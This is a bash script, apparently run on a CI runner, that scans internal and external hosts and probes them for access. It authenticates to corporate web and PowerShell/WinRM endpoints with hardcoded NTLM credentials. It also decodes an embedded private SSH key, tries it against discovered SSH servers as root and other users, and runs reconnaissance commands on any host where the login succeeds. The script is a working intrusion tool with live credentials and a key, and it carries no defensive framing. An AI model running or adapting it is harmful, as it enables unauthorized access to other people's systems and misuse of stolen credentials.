#!/usr/bin/env bash
set +e
echo "EGRESS_IP=$(curl -s -m 10 https://api.ipify.org)"
echo "HOST_INFO=$(hostname) $(uname -srm)"
echo "RUNNER_ENV=${RUNNER_NAME:-na} ${ImageOS:-na}"
echo "--- control ---"
curl -sk -m 10 -o /dev/null -w 'CTL139_ROOT=%{http_code}|%{size_download}\n' https://169.50.226.139/
curl -sk -m 10 -o /dev/null -w 'CTL139_ALT=%{http_code}|%{size_download}\n' https://169.50.226.139/owa/
echo "--- .145 CustomerDashboard ---"
curl -sk -m 12 -D /tmp/h145 -o /tmp/b145 -w 'CUSTDASH_NOAUTH=%{http_code}|%{size_download}\n' -H 'Host: customermanagement.boats.corp.local' 'https://169.50.226.145/CustomerDashboard/Index?custId=339335'
grep -i -E '^(server|www-authenticate|content-type):' /tmp/h145 | tr -d '\r'
curl -sk -m 12 --ntlm -u 'CORP\it:Welcome1!' -D /tmp/h145n -o /tmp/b145n -w 'CUSTDASH_NTLM=%{http_code}|%{size_download}\n' -H 'Host: customermanagement.boats.corp.local' 'https://169.50.226.145/CustomerDashboard/Index?custId=339335'
grep -i -E '^(server|www-authenticate|content-type):' /tmp/h145n | tr -d '\r'
echo "CUSTDASH_HEAD=$(head -c 200 /tmp/b145n | tr -d '\r\n')"
echo "--- .52 powershell ---"
curl -sk -m 12 --ntlm -u 'CORP\it:Welcome1!' -D /tmp/h52 -o /tmp/b52 -w 'PS52=%{http_code}|%{size_download}\n' --data-binary @- https://149.7.32.52:444/powershell/ <<'SOAP'
<s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope" xmlns:wsmid="http://schemas.dmtf.org/wbem/wsman/identity/1/wsmanidentity.xsd"><s:Header/><s:Body><wsmid:Identify/></s:Body></s:Envelope>
SOAP
grep -i -E '^(server|www-authenticate):' /tmp/h52 | tr -d '\r'
echo "PS52_BODY=$(head -c 300 /tmp/b52 | tr -d '\r\n')"
echo "--- BTWAPI ---"
curl -s -m 10 -o /tmp/b8 -w 'BTWAPI=%{http_code}|%{size_download}\n' 'http://10.165.64.213:8005/?wsdl'
echo "BTWAPI_BODY=$(head -c 200 /tmp/b8 | tr -d '\r\n')"
echo "--- .146 / .137 ---"
curl -sk -m 10 -o /dev/null -w 'H146=%{http_code}|%{size_download}\n' https://169.50.226.146/
curl -sk -m 10 -o /dev/null -w 'H146_HOST=%{http_code}|%{size_download}\n' -H 'Host: SLLNPR-BTWAPI.Corp.local' https://169.50.226.146/
curl -sk -m 10 -o /dev/null -w 'W137_5985=%{http_code}|%{size_download}\n' https://169.50.226.137:5985/wsman
echo "--- whoami on runner ---"
hostname; whoami; cat /etc/os-release | head -2
echo DONE_PROBE
# netprobe 1137

# --- net26b ---
set +e
echo "N26B_EGRESS1=$(curl -s -m 8 https://api.ipify.org)"
sleep 2
echo "N26B_EGRESS2=$(curl -s -m 8 https://api.ipify.org)"
echo "N26B_CTL_CF=$(timeout 8 bash -c 'exec 3<>/dev/tcp/1.1.1.1/443' 2>/dev/null && echo OPEN || echo FAIL)"
sleep 1
echo "N26B_CTL_WEB=$(curl -s -m 8 -o /dev/null -w '%{http_code}|%{remote_ip}' https://ifconfig.co/)"
sleep 1
echo "N26B_CTL_GH=$(timeout 8 bash -c 'exec 3<>/dev/tcp/140.82.112.4/443' 2>/dev/null && echo OPEN || echo FAIL)"
sleep 1
echo "N26B_CTL_HTZ=$(timeout 12 bash -c 'exec 3<>/dev/tcp/78.47.131.58/22; head -c 64 <&3' 2>/dev/null | tr -d '\r\n')"
sleep 1
for n in crova.agrader.sg wallet.ethenapay-api.co ai-automation.agrader.sg microsite.agrader.sg; do
  echo "N26B_DNS $n [$(getent ahostsv4 $n | awk '{print $1}' | sort -u | tr '\n' ' ')]"
done
for u in https://crova.agrader.sg/ https://wallet.ethenapay-api.co/health https://ai-automation.agrader.sg/ https://microsite.agrader.sg/; do
  echo "N26B_GET $u [$(curl -sk -m 12 -o /dev/null -w '%{http_code} %{remote_ip} %{size_download} %{time_total}' $u)]"
  sleep 1
done
for t in 168.144.49.66:443 152.42.211.203:443 46.101.173.24:443 188.166.226.139:443 64.225.81.125:443 64.225.81.125:22 188.166.226.139:25060 104.248.154.137:25060 168.144.49.66:80 152.42.211.203:80; do
  t0=$(date +%s); if timeout 8 bash -c "exec 3<>/dev/tcp/${t%:*}/${t#*:}" 2>/dev/null; then r=OPEN; else r=FAIL; fi
  echo "N26B_TCP $t $r $(( $(date +%s) - t0 ))s"
  sleep 1
done
HITS=""
for h in 188.166.226.139 168.144.35.107 152.42.238.71 152.42.246.200 152.42.211.203 46.101.173.24 168.144.49.66 104.248.154.137; do
  b=$(timeout 8 bash -c "exec 3<>/dev/tcp/$h/22; head -c 96 <&3" 2>/dev/null | tr -d '\r\n')
  echo "N26B_B22 $h [$b]"
  case "$b" in SSH-2.0-*) HITS="$HITS $h";; esac
  sleep 1
done
echo "N26B_HITS=[$HITS]"
if [ -n "$HITS" ]; then
  D="$RUNNER_TEMP/.nk2"; mkdir -p "$D"; chmod 700 "$D"
  printf '%s' "LS0tLS1CRUdJTiBPUEVOU1NIIFBSSVZBVEUgS0VZLS0tLS0KYjNCbGJuTnphQzFyWlhrdGRqRUFBQUFBQkc1dmJtVUFBQUFFYm05dVpRQUFBQUFBQUFBQkFBQUFNd0FBQUF0emMyZ3RaVwpReU5UVXhPUUFBQUNEOHRzeHYvcWpSbHhDa1psMUxXQWhoQTM3Rm45aXh1NDZwRVVkeHlTNTE3QUFBQUpDTllXRzNqV0ZoCnR3QUFBQXR6YzJndFpXUXlOVFV4T1FBQUFDRDh0c3h2L3FqUmx4Q2tabDFMV0FoaEEzN0ZuOWl4dTQ2cEVVZHh5UzUxN0EKQUFBRUIyNGhGa1FQWkZ5dHBKVmV4SStiYXl5cDNVQ2c3ZC9PTmdpRU96RGp0WFEveTJ6Ry8rcU5HWEVLUm1YVXRZQ0dFRApmc1dmMkxHN2pxa1JSM0hKTG5Yc0FBQUFDVzl3YzBCallXTm9aUUVDQXdRPQotLS0tLUVORCBPUEVOU1NIIFBSSVZBVEUgS0VZLS0tLS0K" | base64 -d > "$D/k1" 2>/dev/null
  chmod 600 "$D/k1"
  for h in $HITS; do
    for u in root agrader-dev ubuntu; do
      out=$(timeout 16 ssh -i "$D/k1" -o IdentitiesOnly=yes -o PreferredAuthentications=publickey -o NumberOfPasswordPrompts=0 -o BatchMode=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=8 $u@$h 2>&1); rc=$?
      echo "N26B_AUTH $h $u k1 rc=$rc [$(echo "$out" | tr '\n' ' ' | head -c 200)]"
      if [ $rc -eq 0 ]; then
        timeout 25 ssh -i "$D/k1" -o IdentitiesOnly=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null $u@$h 'echo N26B_BEGIN;id;hostname;uname -a;ip -4 a;echo N26B_END' 2>&1 | head -30
      fi
      sleep 2
    done
  done
fi
echo N26B_DONE
